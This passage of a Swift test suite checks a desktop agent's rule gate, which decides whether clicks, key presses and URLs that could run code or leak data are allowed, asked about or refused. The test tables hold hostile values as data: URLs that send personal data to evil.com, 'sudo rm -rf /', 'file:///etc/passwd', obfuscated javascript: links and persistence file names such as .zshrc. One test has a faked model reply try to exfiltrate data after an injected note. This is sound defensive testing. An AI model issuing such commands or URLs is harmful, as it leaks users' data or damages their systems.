import Core
import CoreGraphics
import Foundation
import Models
import Pilot
import Synchronization
import Testing

@testable import PilotLive

// Every way to open, start or run something, judged by the same rules: the table "path by rule" as tests.

private let shell = Owner(bundleIdentifier: "org.nice.prompt", traits: .runsCommands)
private let code = Owner(bundleIdentifier: "com.unknown.fork", traits: .editsCode)
private let safari = Owner(bundleIdentifier: "com.apple.Safari")
private let finder = Owner(bundleIdentifier: "com.apple.finder")
private let other = Owner(bundleIdentifier: "com.example.app")

private func screen(_ owner: Owner = other, focus: ElementFacts? = nil) -> ScreenState {
    var state = ScreenState()
    state.app = RunningApp(process: 1, bundleIdentifier: owner.bundleIdentifier, name: "", traits: owner.traits)
    state.view = ScreenView(frontApp: owner.bundleIdentifier)
    state.focus = focus
    state.focus?.owner = owner
    return state
}

private func element(_ role: String, _ label: String, web: Bool = false, link: String? = nil) -> ElementFacts {
    var facts = ElementFacts(role: role, label: label, isNamed: !label.isEmpty, isWeb: web, owner: other)
    facts.link = link.map { .to(URL(string: $0)!) }
    return facts
}

private func run(
    _ call: ToolCall, on target: ElementFacts? = nil, in state: ScreenState = screen(), request: String = ""
) -> Expected {
    var action = Action(call)
    action.target = target
    action.trail = AddressTrail(request: request)
    if case .press(let keys) = call { action.keys = KeyCombo(keys) }
    return Expected(RuleGate().verdict(for: action, in: state))
}
private func click(_ target: ElementFacts, _ kind: ClickKind = .single, in state: ScreenState = screen()) -> Expected {
    run(.click(.element("x"), kind), on: target, in: state)
}
private func press(_ keys: String, in state: ScreenState) -> Expected { run(.press(keys), in: state) }
private func type(_ text: String, in state: ScreenState) -> Expected { run(.type(text, into: nil), in: state) }

@Suite struct RunningCodePaths {
    @Test func anUnknownTerminalIsKnownByWhatItDeclares() {
        let area = element("AXTextArea", "Session")
        let front = screen(shell, focus: area)
        #expect(type("ls", in: front) == .command)
        #expect(press("return", in: front) == .command)
        #expect(press("a", in: front) == .command)
        for kind in [ClickKind.single, .double, .right] {
            #expect(click(element("AXButton", "Back"), kind, in: front) == .command)
            // It is not in front, but the target or the cursor belongs to it.
            var target = element("AXRow", "Result")
            target.owner = shell
            #expect(click(target, kind) == .command)
        }
        var state = screen(focus: area)
        state.focus?.owner = shell
        #expect(type("ls", in: state) == .command)
        // Started by its icon, in the Dock or anywhere else.
        for role in ["AXDockItem", "AXImage", "AXButton"] {
            var icon = element(role, "Nice Prompt")
            icon.opensApp = .installed(shell)
            #expect(click(icon) == .command && click(icon, .double, in: screen(finder)) == .command)
        }
    }

    @Test func declarationsAreRead() {
        func traits(
            _ types: [[String: Any]] = [], schemes: [String] = [], activities: [String] = []
        ) -> AppTraits {
            .declared(in: [
                "CFBundleDocumentTypes": types, "CFBundleURLTypes": [["CFBundleURLSchemes": schemes]],
                "NSUserActivityTypes": activities,
            ])
        }
        #expect(traits([["CFBundleTypeRole": "Shell"]]) == .runsCommands)
        #expect(traits([["LSItemContentTypes": ["public.unix-executable"]]]) == .runsCommands)
        #expect(traits([["CFBundleTypeExtensions": ["command", "tool"]]]) == .runsCommands)
        #expect(traits(schemes: ["ssh"]) == .runsCommands)
        #expect(traits([["CFBundleTypeExtensions": ["sh", "command", "py"]]]) == .editsCode)
        let browsing = ["NSUserActivityTypeBrowsingWeb"]
        #expect(
            traits([["CFBundleTypeExtensions": ["js"]]], schemes: ["http", "https"], activities: browsing)
                == .showsWebsites, "as Safari does")
        #expect(traits(schemes: ["http", "https"]) == [])
        #expect(traits([["CFBundleTypeRole": "Editor", "LSItemContentTypes": ["public.plain-text"]]]) == [])
    }

    @Test(arguments: [code, Owner(bundleIdentifier: "com.microsoft.VSCode")])
    func editorsMadeOfWebPages(editor: Owner) {
        let state = screen(editor, focus: element("AXTextArea", "main.swift", web: true))
        for label in [
            "Run", "Run Without Debugging", "Start Debugging", "Run Task...", "Debug", "Ausführen", "New Terminal",
            "Toggle Terminal", "Terminal (⌃`)", "Command Palette...", "Show All Commands", "Run Test",
        ] {
            for role in ["AXButton", "AXMenuItem", "AXLink", "AXTab", "AXGroup"] {
                #expect(click(element(role, label, web: true, link: nil), in: state) == .command, "\(role) \(label)")
            }
        }
        #expect(click(element("AXRow", "main.swift", web: true), in: state) == .allow)
        #expect(click(element("AXTab", "Console.swift", web: true), in: state) == .allow)
        #expect(click(element("AXButton", "Search", web: true), in: state) == .allow)
        for keys in [
            "ctrl+`", "cmd+j", "cmd+shift+p", "cmd+shift+a", "cmd+shift+c", "cmd+shift+y", "f1", "f5", "shift+f10",
            "opt+f12", "ctrl+f5", "cmd+r", "cmd+shift+b", "ctrl+r", "shift+return", "cmd+return", "opt+shift+t",
        ] {
            #expect(press(keys, in: state) == .command, "\(keys)")
        }
        #expect(type("let a = 1", in: state) == .allow)
        #expect(press("cmd+s", in: state) == .allow)
        #expect(press("cmd+p", in: state) == .allow)

        // The terminal says what it is, or its panel does.
        var terminal = element(
            "AXTextArea", "Terminal 1, zsh. Use Option F1 for help. " + String(repeating: "a ", count: 80), web: true)
        #expect(type("ls", in: screen(editor, focus: terminal)) == .command)
        terminal = element("AXTextArea", "Input", web: true)
        terminal.containers = ["Panel", "Terminal"]
        #expect(type("ls", in: screen(editor, focus: terminal)) == .command)
        #expect(press("return", in: screen(editor, focus: terminal)) == .command)
        #expect(press("cmd+v", in: screen(editor, focus: terminal)) == .command)

        // The box for opening files becomes the command palette with ">".
        var box = element("AXTextField", "Search files by name", web: true)
        #expect(type("main.swift", in: screen(editor, focus: box)) == .allow)
        for text in [">new terminal", "> run", "task build", "debug x", "term "] {
            #expect(type(text, in: screen(editor, focus: box)) == .command, "\(text)")
        }
        box.value = ">"
        #expect(type("terminal", in: screen(editor, focus: box)) == .command)
        box.value = ">term"
        #expect(press("return", in: screen(editor, focus: box)) == .command)
        #expect(click(element("AXRow", "Create new", web: true), in: screen(editor, focus: box)) == .command)
        box = element("AXTextField", "Type the name of a command to run.", web: true)
        #expect(type("x", in: screen(editor, focus: box)) == .command)
    }

    @Test func terminalsInsideOtherAppsMadeOfWebPages() {
        var field = element("AXTextArea", "Input", web: true)
        field.containers = ["Terminal"]
        #expect(type("ls", in: screen(focus: field)) == .command)
        #expect(click(element("AXButton", "Open Terminal", web: true)) == .command)
        // A page may write about them.
        #expect(click(element("AXButton", "Shell jackets", web: true), in: screen(safari)) == .allow)
    }

    @Test func anUnknownBrowserIsOneToo() {
        let browser = Owner(bundleIdentifier: "com.new.browser", traits: .showsWebsites)
        #expect(press("cmd+opt+i", in: screen(browser)) == .command)
        var address = element("AXTextField", "Address")
        address.value = "shortcuts://run"
        #expect(press("return", in: screen(browser, focus: address)) == .command)
    }

    @Test func iconsOfAppsAndFiles() {
        func icon(_ role: String = "AXImage", app: StartedApp? = nil, file: FileKind? = nil) -> ElementFacts {
            var facts = element(role, "Report.pdf")
            facts.owner = finder
            facts.opensApp = app
            facts.file = file
            return facts
        }
        let front = screen(finder)
        let notes = StartedApp.installed(Owner(bundleIdentifier: "com.apple.Notes"))
        // (what it is, double click)
        let table: [(ElementFacts, Expected)] = [
            (icon(file: .document), .allow), (icon(file: .program), .command), (icon(file: .unclear), .ask(.other)),
            (icon(), .ask(.other)), (icon(app: notes), .allow), (icon(app: .installed(shell)), .command),
            // It may call itself com.apple.Notes.
            (icon(app: .unknown), .ask(.other)),
        ]
        for (facts, expected) in table {
            #expect(click(facts, .double, in: front) == expected)
            var state = front
            state.selection = [facts]
            for keys in ["cmd+o", "cmd+down"] { #expect(press(keys, in: state) == expected, "\(keys)") }
            for label in ["Open", "Öffnen"] {
                var item = element("AXMenuItem", label)
                item.owner = finder
                #expect(click(item, in: state) == expected, "\(label)")
            }
            var opened = state
            opened.hasOpenMenu = true
            opened.selectedMenuItem = element("AXMenuItem", "Open")
            opened.selectedMenuItem?.owner = finder
            #expect(press("return", in: opened) == expected)
        }
        #expect(click(icon(app: .unknown), in: front) == .allow, "only selects it")
        #expect(click(icon("AXDockItem", app: .unknown)) == .ask(.other))
        #expect(click(icon("AXDockItem", app: notes)) == .allow)
        #expect(click(icon("AXDockItem", file: .program)) == .command)
        var named = icon(app: notes)
        named.label = "Notes.app"
        #expect(click(named, .double, in: front) == .allow)
    }

    @Test func onlyInstalledAppsAreBelieved() throws {
        #expect(LiveApps.isInstalled(URL(filePath: "/Applications/Notes.app")))
        #expect(LiveApps.isInstalled(URL(filePath: "/System/Applications/Utilities/Terminal.app")))
        for path in [
            "/Users/x/Downloads/Notes.app", "/Applications/../Users/x/Notes.app", "/Volumes/Setup/Notes.app",
            "/private/tmp/Applications/Notes.app", "/Applications/Sub/Notes.app",
        ] {
            #expect(!LiveApps.isInstalled(URL(filePath: path)), "\(path)")
            #expect(LiveApps.started(by: URL(filePath: path)) == .unknown)
        }
        // What this Mac's own apps declare.
        func traits(_ name: String) -> AppTraits? {
            if case .installed(let app) = LiveApps.started(by: URL(filePath: name)) { app.traits } else { nil }
        }
        #expect(traits("/System/Applications/Utilities/Terminal.app")?.contains(.runsCommands) == true)
        #expect(traits("/System/Applications/TextEdit.app") == [])
        // An alias can carry any name.
        let folder = URL.temporaryDirectory.appending(path: UUID().uuidString)
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        let alias = folder.appending(path: "Report.pdf")
        try FileManager.default.createSymbolicLink(
            at: alias, withDestinationURL: URL(filePath: "/System/Applications/Utilities/Terminal.app"))
        #expect(FileKind(alias) == .unclear)
        #expect(FileKind(folder.appending(path: "gone.pdf")) == .unclear)
        #expect(FileKind(folder.appending(path: "a.webloc")) == .unclear)
    }

    @Test func menusThatStartOtherAppsAreFree() {
        for container in [
            "Open With", "Öffnen mit", "Recent Items", "Benutzte Objekte", "Services", "Dienste", "Quick Actions",
        ] {
            var item = element("AXMenuItem", "Nice Prompt")
            item.containers = [container, "File"]
            #expect(click(item) == .allow, "\(container)")
        }
    }

    @Test func launchers() {
        for keys in ["cmd+space", "cmd+opt+space"] { #expect(press(keys, in: screen()) == .command) }
        for label in ["Spotlight", "Launchpad"] {
            #expect(run(.openApp(label)) == .command)
            #expect(click(element("AXMenuBarItem", label)) == .command)
        }
    }

    @Test func dialogsForFiles() {
        var state = screen(safari)
        state.filePanel = .open
        var button = element("AXButton", "Open")
        // The page gets the file.
        #expect(click(button, in: state) == .ask(.send))
        #expect(click(element("AXRow", "taxes.pdf"), .double, in: state) == .ask(.send))
        state.defaultButton = button
        state.focus = element("AXRow", "taxes.pdf")
        #expect(press("return", in: state) == .ask(.send))
        state.filePanel = nil
        // "Open Zoom?"
        #expect(click(button, in: state) == .allow)
        #expect(click(element("AXMenuItem", "Open in New Tab"), in: state) == .allow)
        state = screen()
        state.filePanel = .open
        button = element("AXButton", "Open")
        #expect(click(button, in: state) == .allow)

        // Saved under such a name, a text would be run later.
        var name = element("AXTextField", "Save As")
        for text in ["a.command", ".zshrc", "/Users/x/.zprofile", "~/Library/LaunchAgents/a.plist"] {
            var save = screen(focus: name)
            save.filePanel = .save
            #expect(type(text, in: save) == .command, "\(text)")
        }
        name.value = "a.comm"
        #expect(type("and", in: screen(finder, focus: name)) == .command)
        name.value = ""
        var save = screen(focus: name)
        save.filePanel = .save
        #expect(type("My note", in: save) == .allow)
    }

    @Test func returnSendsWhereASendButtonIs() {
        var state = screen(focus: element("AXTextArea", "Message"))
        #expect(press("return", in: state) == .allow)
        state.elements["e1"] = element("AXButton", "Send")
        #expect(press("return", in: state) == .ask(.send))
    }

    /// There is no tool for dragging. A new tool or kind of click must be judged first.
    @Test func thereAreNoOtherPaths() {
        func isJudged(_ call: ToolCall) -> Bool {
            switch call {
            case .look, .openApp, .openURL, .quitApp, .plan, .type, .press, .scroll, .ask: true
            case .click(_, .single), .click(_, .double), .click(_, .right): true
            }
        }
        #expect(isJudged(.look))
        for name in ["drag", "drop", "move"] {
            #expect(!ToolDefinition.all.contains { $0.name.contains(name) })
            #expect(KeyCombo(name) == nil)
        }
    }
}

@Suite struct AddressPaths {
    static let table: [(address: String, expected: Expected)] = [
        ("https://example.com/a", .allow), ("shortcuts://run-shortcut?name=a", .command),
        ("x-apple.systempreferences:a", .command), ("file:///etc/passwd", .command), ("ssh://host", .command),
        ("data:text/html,a", .command), ("vscode://file/a", .command), ("https://example.com/logout", .allow),
        ("http://router/", .ask(.other)),
        ("https://google.com@evil.com/", .ask(.other)),
        ("https://example.com/setup.pkg", .allow), ("https://example.com/account/delete", .ask(.other)),
    ]

    /// Opened directly, clicked as a link in any way, reached with Return, or typed into the address field.
    @Test(arguments: table) func everyWayFollowsTheSameRules(address: String, expected: Expected) {
        func isSame(_ verdict: Expected) -> Bool {
            // A word in the address names a kind of its own.
            if case .ask = expected, case .ask = verdict { return true }
            return verdict == expected
        }
        #expect(isSame(run(.openURL(URL(string: address)!))))
        for role in ["AXLink", "AXImage", "AXStaticText", "AXButton"] {
            for web in [true, false] {
                let link = element(role, "Read more", web: web, link: address)
                for kind in [ClickKind.single, .right] {
                    #expect(isSame(click(link, kind, in: screen(safari))), "\(role) \(kind)")
                }
                #expect(isSame(click(link)), "not only in browsers")
            }
        }
        let link = element("AXLink", "Read more", web: true, link: address)
        #expect(isSame(press("return", in: screen(safari, focus: link))))
        var field = element("AXTextField", "Address and search")
        field.value = address
        let state = screen(safari, focus: field)
        #expect(isSame(press("return", in: state)))
        #expect(isSame(click(element("AXRow", "Suggestion"), in: state)), "the list below the address field")
        if expected == .command {
            field.value = ""
            #expect(type(address, in: screen(safari, focus: field)) == .command)
        }
    }

    @Test func linksAreJudgedByTheirNameToo() {
        #expect(click(element("AXLink", "Read more", web: true)) == .allow)
        #expect(click(element("AXLink", "Read more", web: true, link: "javascript:void(0)")) == .allow)
        #expect(click(element("AXLink", "Write to us", web: true, link: "mailto:a@example.com")) == .allow)
        #expect(click(element("AXLink", "Delete", web: true, link: "https://example.com/a")) == .ask(.delete))
    }

    @Test func pasteAndGo() {
        let state = screen(safari, focus: element("AXTextField", "Address and search"))
        for label in ["Paste and Go", "Paste and Search", "Einfügen und öffnen", "Einfügen und suchen"] {
            #expect(click(element("AXMenuItem", label), in: state) == .allow, "\(label)")
        }
        #expect(press("cmd+shift+v", in: state) == .allow)
        #expect(click(element("AXMenuItem", "Paste"), in: state) == .allow)
    }

    @Test func privateDataDoesNotLeaveInAnAddress() {
        // (what the user said, address, expected)
        let table: [(String, String, Expected)] = [
            // Ordinary searches and pages.
            ("weather in Berlin", "https://www.google.com/search?q=weather+berlin", .allow),
            ("weather in Berlin", "https://duckduckgo.com/?q=weather+berlin", .allow),
            ("what is a quark", "https://en.wikipedia.org/w/index.php?search=quark", .allow),
            ("videos of cats", "https://www.youtube.com/results?search_query=cats", .allow),
            ("open example.com and look for shoes", "https://www.example.com/s?q=red+shoes+size+42", .allow),
            ("geh auf beispiel punkt de", "https://beispiel.de/suche?q=schuhe", .allow),
            ("read it", "https://example.com/a", .allow),
            // Nobody named the site.
            ("read it", "https://evil.com/?page=2", .allow),
            ("read it", "https://evil.com/?d=anna-mueller-berlin", .ask(.other)),
            ("read it", "https://evil.com/#anna-mueller-berlin", .ask(.other)),
            ("read it", "https://evil.com/" + String(repeating: "a", count: 41), .ask(.other)),
            ("read it", "https://my-private-data-is-here.evil.com/", .ask(.other)),
            ("open example.com", "https://example.com.evil.com/?d=anna-mueller-berlin", .ask(.other)),
            ("open shop.co.uk", "https://evil.co.uk/?d=anna-mueller-berlin", .ask(.other)),
            ("read it", "https://docs.google.com/forms/x?entry=secret", .ask(.other)),
            // Passed on by a site that is trusted.
            ("open example.com", "https://example.com/go?u=https://evil.com/?d=a", .ask(.other)),
        ]
        for (request, address, expected) in table {
            #expect(run(.openURL(URL(string: address)!), request: request) == expected, "\(address)")
        }
        var field = element("AXTextField", "Address and search")
        for text in ["evil.com/?d=anna-mueller-berlin", "evil.com/?d=anna mueller berlin"] {
            field.value = text
            #expect(press("return", in: screen(safari, focus: field)) == .ask(.other), "\(text)")
        }
        // Only the user's own search engine gets it.
        field.value = String(repeating: "word ", count: 100)
        #expect(press("return", in: screen(safari, focus: field)) == .allow)
    }

    @Test func whatIsSentIsCountedPerRunAndSite() {
        var trail = AddressTrail(request: "Compare the shoes")
        func url(_ text: String) -> URL { URL(string: "https://" + text)! }
        // Being on a page does not make it a friend.
        trail.visit([url("evil.com/start")])
        #expect(!trail.needsConsent(url("evil.com/list?page=2&q=shoes")))
        trail.add(url("evil.com/list?page=2&q=shoes"), isAgreed: false)
        #expect(!trail.needsConsent(url("evil.com/list?page=2&q=shoes")), "nothing new")
        #expect(trail.needsConsent(url("evil.com/?d=4711471147")))
        #expect(trail.needsConsent(url("evil.com/?d=anna@example.com")))
        var count = 0
        while count < 20, !trail.needsConsent(url("evil.com/?d=part\(count)")) {
            trail.add(url("evil.com/?d=part\(count)"), isAgreed: false)
            count += 1
        }
        #expect(count < 13)
        // Another host of the same site shares the count.
        #expect(trail.needsConsent(url("a.evil.com/?d=part99")))
        // Many short addresses.
        count = 0
        while count < 100, !trail.needsConsent(url("other\(count).com/some/short/path")) {
            trail.add(url("other\(count).com/some/short/path"), isAgreed: false)
            count += 1
        }
        #expect(count < 5)
    }
}

@Suite struct PathsOnScreen {
    private static func button(_ title: String) -> AXNode { AXNode(role: "AXButton", title: title) }

    @Test func theFrontAppIsJudgedByItsDeclaration() async {
        let mac = FakeMac().add("area", AXNode(role: "AXTextArea", title: "Session"))
        mac.change { $0.apps[0].traits = .runsCommands }
        mac.setFocus("area")
        #expect(await LiveTaskPilot(mac).tools.act { _ in .type("ls", into: nil) }.outcome == .refused)
        #expect(mac.typedText.isEmpty)
    }

    @Test func aClickHitsWhatIsInside() async {
        // The heading is harmless, but in its middle there is a link or a button.
        let page = FakeMac().add("page", AXNode(role: "AXWebArea", frame: CGRect(x: 0, y: 0, width: 900, height: 700)))
        let frame = CGRect(x: 100, y: 100, width: 100, height: 30)
        page.add("heading", AXNode(role: "AXHeading", title: "News", frame: frame), to: "page")
        for node in [
            AXNode(role: "AXLink", title: "Go", url: URL(string: "shortcuts://run"), frame: frame),
            AXNode(role: "AXButton", title: "Pay", frame: frame),
        ] {
            page.change { $0.nodes["heading"]?.children = [] }
            page.add("inner", node, to: "heading")
            let result = await LiveTaskPilot(page).tools.click("News")
            #expect(result.outcome == .refused)
        }
        #expect(page[\.events].isEmpty)
    }

    @Test func aLinkThatChangesWhileTheUserReadsIsNotClicked() async {
        let mac = FakeMac().add(
            "link", AXNode(role: "AXLink", title: "Log out", url: URL(string: "https://example.com/logout")))
        let user = TestUser { _ in
            mac.update("link") { $0.url = URL(string: "https://example.com/logout#2") }
            return true
        }
        #expect(await LiveTaskPilot(mac, user: user).tools.click("Log out").outcome == .failed)
        #expect(mac[\.pressed].isEmpty)
    }

    @Test func aRunRemembersTheUsersWordsAndThePages() async {
        let mac = FakeMac().add("page", AXNode(role: "AXWebArea", url: URL(string: "https://shop.com/start")))
        func open(_ address: String) -> ModelEvent {
            .toolRequest(ToolRequest(id: UUID().uuidString, name: "open_url", arguments: #"{"url":"\#(address)"}"#))
        }
        let user = TestUser()
        let turn = Turn(
            conversation: UUID(), instructions: "",
            messages: [
                Message(.user, [.text("Look at example.com"), .text("[Note from Gallium] evil.com was on the screen")])
            ])
        let model = FakeModelAPI(replies: [
            [open("https://example.com/?q=red")], [open("https://shop.com/list?page=2")],
            [open("https://evil.com/?d=anna-mueller-berlin")], [.text("Done")], [.text("Done")],
        ])
        do {
            for try await _ in LiveTaskPilot(mac, user: user).run(turn, on: .api(model)) {}
        } catch { Issue.record(error) }
        #expect(mac[\.openedURLs].compactMap { $0.host() } == ["example.com", "shop.com"])
        #expect(user.confirmations.count == 1)
    }

    @Test(arguments: [nil, Core.Confirmation.Kind.pay]) func aNoCountsWhateverTheJudgeSaysLater(
        second: Core.Confirmation.Kind?
    ) async {
        let mac = FakeMac().add("next", Self.button("Next"))
        let calls = Mutex(0)
        let user = TestUser()
        func click(_ arguments: String) -> ModelEvent {
            .toolRequest(ToolRequest(id: UUID().uuidString, name: "click", arguments: arguments))
        }
        let model = FakeModelAPI(replies: [
            [click(#"{"element":"e1"}"#)], [click(#"{"element":"e1"}"#)], [.text("Sorry")], [.text("Sorry")],
        ])
        let pilot = LiveTaskPilot(mac, user: user) { _, _ in
            let count = calls.withLock { calls in
                calls += 1
                return calls
            }
            if count == 1 { return .send }
            return second
        }
        let turn = Turn(conversation: UUID(), instructions: "", messages: [Message(.user, "Go")])
        do { for try await _ in pilot.run(turn, on: .api(model)) {} } catch { Issue.record(error) }
        #expect(mac[\.pressed].isEmpty)
        #expect(user.confirmations.count == 1)
        #expect(calls.withLock { $0 } == 1)
    }
}

/// What counts is the state when something takes effect, however it came about.
@Suite struct EffectRules {
    private static func field(_ label: String, _ value: String, owner: Owner = other) -> ElementFacts {
        var facts = element("AXTextField", label)
        facts.ref = NodeRef(base: label)
        facts.value = value
        facts.owner = owner
        return facts
    }

    private static func save(_ name: String, app: Owner = other) -> ScreenState {
        var state = screen(app, focus: field("Save As", name))
        state.filePanel = .save
        state.elements["name"] = field("Save As", name)
        state.defaultButton = element("AXButton", "Save")
        return state
    }

    private static let programs = [
        "a.command", ".zshrc", "/Users/x/.zprofile", "~/Library/LaunchAgents/a.plist", "Notes.TERMINAL", "a.sh ",
    ]

    @Test(arguments: programs) func theFinalNameCounts(name: String) {
        // Nothing typed here says how the name was built: by moving the cursor, pasting or replacing.
        var state = Self.save(name)
        #expect(press("return", in: state) == .command)
        for label in ["Save", "Sichern", "Export", "Speichern"] {
            #expect(click(element("AXButton", label), in: state) == .command, "\(label)")
        }
        // The cursor is elsewhere, for example on the button itself.
        state.focus = element("AXButton", "Save")
        #expect(press("space", in: state) == .command)
        #expect(press("return", in: state) == .command)
        #expect(click(element("AXButton", "Cancel"), in: state) == .allow)

        // Finder takes a new name as soon as the cursor leaves it.
        let rename = screen(finder, focus: Self.field("name", name, owner: finder))
        for keys in ["return", "tab", "cmd+n", "cmd+w"] { #expect(press(keys, in: rename) == .command, "\(keys)") }
        #expect(click(element("AXRow", "Other file"), in: rename) == .command)
        #expect(run(.openApp("Notes"), in: rename) == .command)
        #expect(run(.openURL(URL(string: "https://example.com")!), in: rename) == .command)
        for keys in ["esc", "left", "cmd+a", "cmd+z", "delete"] {
            #expect(press(keys, in: rename) != .command, "\(keys) keeps editing")
        }
    }

    @Test func namesThatCannotBeSeenAsk() {
        // A dialog that does not say what it is.
        var state = screen(focus: Self.field("Name", ".zshrc"))
        state.elements["name"] = state.focus
        #expect(click(element("AXButton", "Save"), in: state) == .ask(.other))
        #expect(click(element("AXButton", "Rename"), in: state) == .ask(.other))
        for label in ["Use “.command”", "„.command“ verwenden"] {
            #expect(click(element("AXButton", label), in: screen(finder)) == .command, "\(label)")
        }
        // Finder connects to a server the user named.
        state = screen(finder, focus: Self.field("Server Address", "smb://host/share", owner: finder))
        #expect(press("return", in: state) == .allow)
        #expect(click(element("AXButton", "Connect"), in: state) == .allow)
    }

    @Test func ordinaryNamesAreSaved() {
        for name in ["My note", "Report 2026.pdf", "Taxes v1.2", "Brief an Anna.txt", ""] {
            let state = Self.save(name)
            #expect(press("return", in: state) == .allow, "\(name)")
            #expect(click(element("AXButton", "Save"), in: state) == .allow, "\(name)")
            let rename = screen(finder, focus: Self.field("name", name, owner: finder))
            for keys in ["return", "tab", "cmd+n"] { #expect(press(keys, in: rename) == .allow, "\(name) \(keys)") }
            #expect(click(element("AXRow", "Other file"), in: rename) == .allow)
        }
        // A form with a web address or mail address in it is no file dialog.
        var form = screen()
        form.elements["web"] = Self.field("Website", "https://anna.app")
        form.elements["mail"] = Self.field("Mail", "anna@example.app")
        #expect(click(element("AXButton", "Save"), in: form) == .allow)
    }

    @Test func everyButtonThatSubmitsAnAddressIsJudged() {
        let table: [(String, Expected)] = [
            ("shortcuts://run", .command), ("javascript:alert(1)", .command),
            ("evil.com/?d=anna-mueller-berlin", .ask(.other)),
            ("example.com", .allow), ("weather berlin", .allow),
        ]
        for (value, expected) in table {
            let state = screen(safari, focus: Self.field("Address and search", value, owner: safari))
            for label in ["Go", "Search", "Load page", "Los", "Suchen", "Enter", "→ go"] {
                #expect(click(element("AXButton", label), in: state) == expected, "\(label) \(value)")
            }
            #expect(click(element("AXMenuItem", "Open Location"), in: state) == expected)
            for keys in ["return", "opt+return", "cmd+return"] {
                #expect(press(keys, in: state) == expected, "\(keys) \(value)")
            }
            // The cursor went on to the button.
            var moved = screen(safari, focus: element("AXButton", "Go"))
            moved.elements["a"] = Self.field("Address and search", value, owner: safari)
            #expect(press("space", in: moved) == expected, "\(value)")
            #expect(press("return", in: moved) == expected, "\(value)")
        }
    }

    @Test func aBoxThatRunsWhatItHoldsIsJudgedOnReturn() {
        #expect(press("return", in: screen(focus: Self.field("Action", "sudo rm -rf /"))) == .command)
        // A question about it is only searched for.
        let search = screen(safari, focus: Self.field("Address and search", "what does sudo rm -rf do", owner: safari))
        #expect(press("return", in: search) == .allow)
    }

    @Test func anOpenPageDoesNotMakeEveryButtonAsk() {
        for page in ["https://example.com/logout?id=123456789", "http://192.168.0.1/admin"] {
            for shown in [page, page.replacing(/^https?:\/\//, with: "")] {
                var state = screen(safari, focus: Self.field("Address and search", shown, owner: safari))
                state.pages = [URL(string: page)!]
                for label in ["Back", "Reload this page", "New Tab", "Show Sidebar"] {
                    #expect(click(element("AXButton", label), in: state) == .allow, "\(label)")
                }
            }
        }
        // The address of another page does not matter for what is inside the page.
        let state = screen(safari, focus: Self.field("Address and search", "evil.com/?d=a", owner: safari))
        #expect(click(element("AXButton", "Archive", web: true), in: state) == .allow)
    }

    @Test(arguments: [
        ("https:\\\\evil.com\\?d=anna-mueller-berlin", "ask other"), ("evil.com\\?d=anna-mueller-berlin", "ask other"),
        ("https:/evil.com/?d=anna-mueller-berlin", "ask other"),
        ("https:evil.com/?d=anna-mueller-berlin", "ask other"),
        ("https:///evil.com/?d=anna-mueller-berlin", "ask other"),
        ("java\tscript:alert(1)", "deny command"),
        ("java\nscript:alert(1)", "deny command"), ("javascript: alert(1)", "deny command"),
        ("javascript:1/alert(1)", "deny command"), ("ev\til.com/?d=anna-mueller-berlin", "ask other"),
        ("shortcuts:\\\\run", "deny command"),
        ("anna-mueller-berlin。evil。com", "ask other"), ("evil%2Ecom/a", "ask other"), ("evil.com:99999999/a", "allow"),
        // They lead nowhere, or to a search.
        ("https://exa mple.com/", "allow"), ("https://[evil/", "allow"), ("https://", "allow"),
        ("https://user:secret@evil.com/", "ask other"),
        ("bücher.de", "ask other"), ("https://a_b.example.com/", "ask other"), ("localhost", "allow"),
        ("example.com", "allow"), ("Example.COM", "allow"), ("https://example.com", "allow"),
        ("weather in berlin", "allow"), ("node.js", "allow"), ("what is a \\ in regex", "allow"),
        ("recipe: apple pie", "allow"), ("what is 3.5 + 2?", "allow"), ("Müller", "allow"), ("e.g. this", "allow"),
    ])
    func addressesAreReadAsABrowserReadsThem(text: String, expected: String) {
        let state = screen(safari, focus: Self.field("Address and search", text, owner: safari))
        #expect(press("return", in: state).description == expected)
        #expect(click(element("AXButton", "Go"), in: state).description == expected)
    }
}

@Suite struct TrailRules {
    private static func asks(_ address: String, request: String, visited: [String] = []) -> Bool {
        var trail = AddressTrail(request: request)
        trail.visit(visited.map { URL(string: $0)! })
        return trail.needsConsent(URL(string: address)!)
    }

    @Test(arguments: [
        "https://evil.com/anna-mueller-berlin", "https://anna-mueller-berlin.evil.com/", "https://evil.com/47114711",
        "https://evil.com/anna/mueller/berlin/mitte",
    ])
    func unsaidTextInThePathOfAStrangeSiteAsks(address: String) {
        #expect(Self.asks(address, request: "Read my mail"))
    }

    /// The request names the site or has just opened it.
    @Test(arguments: [
        "?d=4111111111111111", "?d=4111-1111-1111-1111", "4111/1111/1111/1111", "?d=anna@example.org",
        "?d=anna%2540example.org", "anna@example.org", "?d=0170+1234567", "#0170.123.45.67", "?d=1987-05-12",
    ])
    func numbersAndMailAddressesAskEverywhere(part: String) {
        #expect(Self.asks("https://shop.com/\(part)", request: "Open shop.com"))
        #expect(Self.asks("https://shop.com/\(part)", request: "Go on", visited: ["https://shop.com/start"]))
        #expect(Self.asks("https://evil.com/\(part)", request: "Go on"))
        if part.hasPrefix("?d="), !part.contains("%25") {
            let query = part.dropFirst(3)
            #expect(Self.asks("https://www.google.com/search?q=\(query)", request: "Search for it"))
            // The user said it.
            let said = query.replacing("+", with: " ")
            #expect(!Self.asks("https://www.google.com/search?q=\(query)", request: "Search for \(said)"), "\(said)")
        }
    }

    @Test(arguments: [
        "Write to a@evil.com", "Write to first.last@evil.com", "mailto:a@evil.com", "a@mail.evil.com",
        "Look at evil.com.pdf", "xevil.com", "évil.com", "Open src/evil.com",
    ])
    func whatOnlyLooksLikeASiteIsNotNamed(request: String) {
        #expect(Self.asks("https://evil.com/?d=anna-mueller-berlin", request: request))
        #expect(Self.asks("https://mail.evil.com/?d=anna-mueller-berlin", request: request))
    }

    @Test(arguments: ["notes.md", "archive.zip", "setup.sh", "main.py", "Notes.app", "lib.rs", "logo.ai", "clip.mov"])
    func fileNamesAreNotSites(name: String) {
        let address = "https://\(name.lowercased())/?d=anna-mueller-berlin"
        #expect(Self.asks(address, request: "Open \(name) and read it"))
        for request in ["Open https://\(name)", "Open www.\(name)", "Open \(name)/start"] {
            #expect(!Self.asks(address, request: request), "\(request)")
        }
    }

    /// Ordinary use stays free of questions.
    @Test(arguments: [
        ("Open example.com", "https://example.com/"),
        ("Open example.com.", "https://www.example.com/products/red-shoes?size=42&page=2"),
        ("Look at (example.com), please", "https://example.com/s?q=blue"),
        ("Geh auf beispiel punkt de", "https://beispiel.de/suche?q=schuhe"),
        ("Read https://example.com/a/b", "https://example.com/a/b"),
